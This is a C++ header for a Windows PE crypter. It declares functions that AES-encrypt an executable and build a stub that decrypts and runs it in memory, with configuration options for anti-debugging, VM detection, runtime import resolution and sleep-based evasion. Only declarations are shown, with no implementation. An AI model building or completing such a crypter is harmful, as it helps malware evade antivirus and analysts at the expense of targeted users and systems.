// language: C++17, file: crypter.h, target: Windows 10/11, MSVC
// PE crypter — encrypts a PE binary, produces a stub that decrypts+runs in memory
#pragma once
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <vector>
#include <string>
#include <cstdint>

// AES-128-CBC key/IV sizes
#define AES_KEY_SIZE 16
#define AES_IV_SIZE  16
#define AES_BLOCK    16

struct CrypterConfig {
    bool antiDebug;      // embed anti-debug checks in stub
    bool antiVM;         // embed VM detection in stub
    bool obfuscateIAT;   // resolve imports at runtime in stub
    bool sleepObfusc;    // sleep + re-check before executing payload
    uint32_t sleepMs;    // ms to sleep before execution (0 = none)
};

struct CryptedPayload {
    std::vector<uint8_t> encryptedData;
    uint8_t key[AES_KEY_SIZE];
    uint8_t iv[AES_IV_SIZE];
    uint32_t originalSize;
    bool     isExecutable;  // EXE vs DLL
};

// Encrypt a PE file
CryptedPayload EncryptPE(const std::vector<uint8_t>& peData);

// Build the stub executable that contains the payload
std::vector<uint8_t> BuildStub(const CryptedPayload& payload, const CrypterConfig& config);

// Save stub to file
bool WriteStub(const std::vector<uint8_t>& stub, const std::wstring& outPath);

// AES-128-CBC primitives (BCrypt-based, no external deps)
bool AES128_CBC_Encrypt(
    const uint8_t* key, const uint8_t* iv,
    const uint8_t* plaintext, size_t len,
    std::vector<uint8_t>& ciphertext);

bool AES128_CBC_Decrypt(
    const uint8_t* key, const uint8_t* iv,
    const uint8_t* ciphertext, size_t len,
    std::vector<uint8_t>& plaintext);

void GenerateRandomBytes(uint8_t* buf, size_t len);
